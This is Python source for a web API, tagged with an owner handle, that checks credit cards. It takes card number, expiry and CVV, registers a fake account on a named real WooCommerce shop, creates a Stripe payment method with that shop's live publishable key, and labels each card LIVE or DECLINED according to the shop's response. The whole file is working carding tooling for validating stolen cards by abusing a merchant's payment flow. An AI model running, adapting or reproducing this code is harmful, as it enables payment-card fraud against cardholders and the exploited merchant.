from http.server import BaseHTTPRequestHandler
from urllib.parse import urlparse, parse_qs
import json
import requests
import random
import string
import re

OWNER = "@rafimhossen"

class handler(BaseHTTPRequestHandler):
    def do_OPTIONS(self):
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')
        self.end_headers()

    def do_GET(self):
        # CORS Headers
        self.send_response(200)
        self.send_header('Content-type', 'application/json')
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()

        # Parse URL and get ?cc= query
        query = urlparse(self.path).query
        params = parse_qs(query)
        cc_data = params.get('cc', [None])[0]

        if not cc_data:
            self.wfile.write(json.dumps({
                "success": False,
                "owner": OWNER,
                "error": "Missing 'cc' parameter. Use: ?cc=NUMBER|MM|YYYY|CVV"
            }).encode('utf-8'))
            return

        # Run the checker
        result = self.check_card_stripe(cc_data)
        
        # Send JSON Response
        self.wfile.write(json.dumps(result, indent=2).encode('utf-8'))

    def check_card_stripe(self, cc_data):
        try:
            ccx = cc_data.strip()
            parts = ccx.split("|")
            if len(parts) < 4:
                return {"success": False, "owner": OWNER, "error": "Invalid format. Use: NUMBER|MM|YYYY|CVV"}
            
            n = parts[0]
            mm = parts[1]
            yy = parts[2]
            cvc = parts[3]
            
            if "20" in yy:
                yy = yy.split("20")[1]
            
            s = requests.session()
            hot = 'www.kidsafeuk.co.uk'
            
            def get_nonce(s):
                try:
                    res = s.get(f'https://{hot}/my-account/', timeout=15)
                    match = re.search(r'name="woocommerce-register-nonce" value="(.*?)"', res.text)
                    return match.group(1) if match else None
                except:
                    return None
            
            def register(s, nonce):
                username = ''.join(random.choices(string.ascii_lowercase, k=8))
                email = f'{username}{random.randint(100, 999)}@gmail.com'
                password = ''.join(random.choices(string.ascii_letters + string.digits, k=12))
                
                headers = {
                    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                    'origin': f'https://{hot}',
                    'referer': f'https://{hot}/my-account/',
                    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36',
                }
                
                data = {
                    'email': email,
                    'password': password,
                    'woocommerce-register-nonce': nonce,
                    '_wp_http_referer': '/my-account/',
                    'register': 'Register',
                }
                
                s.post(f'https://{hot}/my-account/', headers=headers, data=data, timeout=15)
                return email, password
            
            nonce = get_nonce(s)
            if not nonce:
                return {"success": False, "owner": OWNER, "error": "Failed to retrieve registration nonce. Target site might be down or blocking."}
            
            email, password = register(s, nonce)
            
            stripe_headers = {
                'origin': 'https://js.stripe.com',
                'referer': 'https://js.stripe.com/',
                'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
            }
            
            pay_data = f'type=card&card[number]={n}&card[cvc]={cvc}&card[exp_year]={yy}&card[exp_month]={mm}&allow_redisplay=unspecified&billing_details[address][postal_code]=10080&billing_details[address][country]=US&payment_user_agent=stripe.js%2Fd68d8e2c5f%3B+stripe-js-v3%2Fd68d8e2c5f%3B+payment-element%3B+deferred-intent%3B+autopm&key=pk_live_51AMFprJ3cP4COB5QTqTDfXeRz5rY2Ct24Whr2iwdqrrdlXAdx6gz4BrHmpSZH3ArFxKAo0ulhCQMaEXmzCBCR76100Og5H1Rw9&_stripe_version=2024-06-20'
            
            stripe_response = requests.post('https://api.stripe.com/v1/payment_methods', headers=stripe_headers, data=pay_data, timeout=15)
            
            try:
                pm = stripe_response.json()['id']
            except:
                error_msg = stripe_response.json().get('error', {}).get('message', 'Unknown error')
                return {"success": False, "owner": OWNER, "error": f"Stripe Payment Method Error: {error_msg}"}
            
            def get_ajax_nonce(s):
                try:
                    res = s.get(f'https://{hot}/my-account/add-payment-method/', timeout=15)
                    match = re.search(r'"createAndConfirmSetupIntentNonce":"([^"]+)"', res.text)
                    return match.group(1) if match else None
                except:
                    return None
            
            ajax_nonce = get_ajax_nonce(s)
            if not ajax_nonce:
                return {"success": False, "owner": OWNER, "error": "Failed to retrieve ajax nonce."}
            
            confirm_headers = {
                'origin': f'https://{hot}',
                'referer': f'https://{hot}/my-account/add-payment-method/',
                'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36',
                'x-requested-with': 'XMLHttpRequest',
            }
            
            confirm_data = {
                'action': 'wc_stripe_create_and_confirm_setup_intent',
                'wc-stripe-payment-method': pm,
                'wc-stripe-payment-type': 'card',
                '_ajax_nonce': ajax_nonce,
            }
            
            final_response = s.post(f'https://{hot}/wp-admin/admin-ajax.php', headers=confirm_headers, data=confirm_data, timeout=15)
            
            try:
                result_json = final_response.json()
            except:
                return {"success": False, "owner": OWNER, "error": "Failed to parse response from target site."}
            
            if 'data' in result_json and 'error' in result_json['data']:
                error_msg = result_json['data']['error']['message']
                lower_msg = error_msg.lower()
                
                if "insufficient funds" in lower_msg or "insufficient_funds" in lower_msg:
                    return {"success": True, "owner": OWNER, "status": "LIVE", "message": "APPROVED - LIVE (No funds)", "card": ccx, "email": email, "pass": password, "raw_error": error_msg}
                elif "incorrect_number" in lower_msg or "invalid number" in lower_msg:
                    return {"success": True, "owner": OWNER, "status": "DECLINED", "message": "Invalid Number", "card": ccx}
                elif "expired" in lower_msg:
                    return {"success": True, "owner": OWNER, "status": "DECLINED", "message": "Card Expired", "card": ccx}
                elif "cvc" in lower_msg or "security code" in lower_msg:
                    return {"success": True, "owner": OWNER, "status": "DECLINED", "message": "Incorrect CVV", "card": ccx}
                elif "do not honor" in lower_msg:
                    return {"success": True, "owner": OWNER, "status": "DECLINED", "message": "Do Not Honor", "card": ccx}
                elif "pickup card" in lower_msg:
                    return {"success": True, "owner": OWNER, "status": "DECLINED", "message": "Pickup Card", "card": ccx}
                elif "lost card" in lower_msg or "stolen card" in lower_msg:
                    return {"success": True, "owner": OWNER, "status": "DECLINED", "message": "Lost/Stolen Card", "card": ccx}
                else:
                    return {"success": True, "owner": OWNER, "status": "DECLINED", "message": error_msg, "card": ccx}
            else:
                return {"success": True, "owner": OWNER, "status": "LIVE", "message": "APPROVED - Valid", "card": ccx, "email": email, "pass": password}
                
        except Exception as e:
            return {"success": False, "owner": OWNER, "error": f"Internal Server Error: {str(e)}"}
